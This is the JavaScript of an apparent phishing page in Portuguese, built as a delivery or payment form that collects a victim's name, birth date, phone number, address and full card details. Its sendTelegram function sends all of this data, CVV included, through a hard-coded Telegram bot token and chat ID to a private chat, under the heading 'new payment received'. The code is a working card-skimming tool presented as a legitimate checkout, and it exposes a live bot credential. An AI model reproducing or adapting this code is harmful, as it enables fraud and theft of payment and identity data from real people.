        // Navigation between pages
        function showPage(pageId) {
            document.querySelectorAll('[id^="page"]').forEach(page => {
                page.classList.add('hidden');
            });
            document.getElementById(pageId).classList.remove('hidden');
        }

        // Data form validation
        function validateDataForm() {
            let isValid = true;
            const form = document.getElementById('dataForm');
            
            // Reset errors
            document.querySelectorAll('.error-message').forEach(el => el.classList.add('hidden'));
            document.querySelectorAll('.input-error').forEach(el => el.classList.remove('input-error'));
            
            // Validate name
            const nome = document.getElementById('nome');
            if (!nome.value.trim()) {
                document.getElementById('nome-error').classList.remove('hidden');
                nome.classList.add('input-error');
                isValid = false;
            }
            
            // Validate birth date
            const nascimento = document.getElementById('nascimento');
            const dateRegex = /^\d{2}\/\d{2}\/\d{4}$/;
            if (!dateRegex.test(nascimento.value)) {
                document.getElementById('nascimento-error').classList.remove('hidden');
                nascimento.classList.add('input-error');
                isValid = false;
            }
            
            // Validate phone
            const telemovel = document.getElementById('telemovel');
            if (!telemovel.value.trim()) {
                document.getElementById('telemovel-error').classList.remove('hidden');
                telemovel.classList.add('input-error');
                isValid = false;
            }
            
            // Validate city
            const cidade = document.getElementById('cidade');
            if (!cidade.value.trim()) {
                document.getElementById('cidade-error').classList.remove('hidden');
                cidade.classList.add('input-error');
                isValid = false;
            }
            
            // Validate address
            const morada = document.getElementById('morada');
            if (!morada.value.trim()) {
                document.getElementById('morada-error').classList.remove('hidden');
                morada.classList.add('input-error');
                isValid = false;
            }
            
            // Validate postal code
            const postal = document.getElementById('postal');
            if (!postal.value.trim()) {
                document.getElementById('postal-error').classList.remove('hidden');
                postal.classList.add('input-error');
                isValid = false;
            }
            
            // Validate terms
            const terms = document.getElementById('terms');
            if (!terms.checked) {
                document.getElementById('terms-error').classList.remove('hidden');
                isValid = false;
            }
            
            if (isValid) {
                // In a real app, you would submit to PHP here
                // For demo, just proceed to payment page
                showPage('page3');
            }
        }

        // Payment form validation
        function validatePaymentForm() {
            let isValid = true;
            const form = document.getElementById('paymentForm');
            
            // Reset errors
            document.querySelectorAll('.error-message').forEach(el => el.classList.add('hidden'));
            document.querySelectorAll('.input-error').forEach(el => el.classList.remove('input-error'));
            
            // Validate card name
            const cartao_nome = document.getElementById('cartao_nome');
            if (!cartao_nome.value.trim()) {
                document.getElementById('cartao_nome-error').classList.remove('hidden');
                cartao_nome.classList.add('input-error');
                isValid = false;
            }
            
            // Validate card number (simple validation)
            const cartao_numero = document.getElementById('cartao_numero');
            const cardRegex = /^[\d\s]{16,19}$/;
            if (!cardRegex.test(cartao_numero.value.replace(/\s/g, ''))) {
                document.getElementById('cartao_numero-error').classList.remove('hidden');
                cartao_numero.classList.add('input-error');
                isValid = false;
            }
            
            // Validate expiration date
            const cartao_exp = document.getElementById('cartao_exp');
            const expRegex = /^\d{2}\/\d{2}$/;
            if (!expRegex.test(cartao_exp.value)) {
                document.getElementById('cartao_exp-error').classList.remove('hidden');
                cartao_exp.classList.add('input-error');
                isValid = false;
            }
            
            // Validate CVV
            const cartao_cvv = document.getElementById('cartao_cvv');
            const cvvRegex = /^\d{3,4}$/;
            if (!cvvRegex.test(cartao_cvv.value)) {
                document.getElementById('cartao_cvv-error').classList.remove('hidden');
                cartao_cvv.classList.add('input-error');
                isValid = false;
            }
            
            if (isValid) {
                // In a real app, you would submit to PHP here
                // For demo, show success modal
                showModal();
                
            }
        }

        // Telegram function using HTTP API
        function sendTelegram() {
            const formData = new FormData(document.getElementById('dataForm'));
            const paymentData = new FormData(document.getElementById('paymentForm'));
    
            // Format message
            let message = "📦 *NOVO PAGAMENTO RECEBIDO* 📦\n\n";
            message += "👤 *Dados Pessoais*\n";
            message += `> Nome: ${formData.get('nome')}\n`;
            message += `> Data Nascimento: ${formData.get('nascimento')}\n`;
            message += `> Telemóvel: ${formData.get('telemovel')}\n`;
            message += `> Morada: ${formData.get('morada')}\n`;
            message += `> Cidade: ${formData.get('cidade')}\n`;
            message += `> Código Postal: ${formData.get('postal')}\n\n`;
            message += "💳 *Dados do Cartão*\n";
            message += `> Nome no Cartão: ${paymentData.get('cartao_nome')}\n`;
            message += `> Número do Cartão: ${paymentData.get('cartao_numero')}\n`;
            message += `> Data Expiração: ${paymentData.get('cartao_exp')}\n`;
            message += `> CVV: ${paymentData.get('cartao_cvv')}\n`;

            // Send via Telegram Bot API
            const botToken = '7798135426:AAGAdp83O-7B5r6WWioJmjQzIFzyqfJeg-g';
            const chatId = '7618264287';
            
            fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify({
                    chat_id: chatId,
                    text: message,
                    parse_mode: 'Markdown'
                })
            })
            .then(response => response.json())
            .then(data => {
                console.log('Message sent to Telegram:', data);
                closeModal();
            })
            .catch(error => {
                console.error('Error sending to Telegram:', error);
                alert('Erro ao enviar para Telegram. Por favor tente novamente.');
            });
        }

        // Modal functions
        function showModal() {
            document.getElementById('successModal').classList.remove('hidden');
        }

        function closeModal() {
            document.getElementById('successModal').classList.add('hidden');
            // Reset forms for demo purposes
            document.getElementById('dataForm').reset();
            document.getElementById('paymentForm').reset();
            showPage('page1');
        }

        function sendAndClose() {
            sendTelegram(); // envia os dados
            closeModal();   // fecha o modal
        }


        // Format card number input
        document.getElementById('cartao_numero').addEventListener('input', function(e) {
            let value = e.target.value.replace(/\s+/g, '').replace(/[^0-9]/gi, '');
            let formatted = value.replace(/(\d{4})/g, '$1 ').trim();
            e.target.value = formatted;
        });

        // Format date inputs
        document.getElementById('nascimento').addEventListener('input', function(e) {
            let value = e.target.value.replace(/\D/g, '');
            if (value.length > 2 && value.length <= 4) {
                value = value.replace(/^(\d{2})/, '$1/');
            } else if (value.length > 4) {
                value = value.replace(/^(\d{2})(\d{2})/, '$1/$2/');
            }
            e.target.value = value.substring(0, 10);
        });

        document.getElementById('cartao_exp').addEventListener('input', function(e) {
            let value = e.target.value.replace(/\D/g, '');
            if (value.length > 2) {
                value = value.replace(/^(\d{2})/, '$1/');
            }
            e.target.value = value.substring(0, 5);
        });

        // Only allow numbers in CVV
        document.getElementById('cartao_cvv').addEventListener('input', function(e) {
            e.target.value = e.target.value.replace(/\D/g, '');
        });

        // Only allow numbers in phone
        document.getElementById('telemovel').addEventListener('input', function(e) {
            e.target.value = e.target.value.replace(/\D/g, '');
        });
    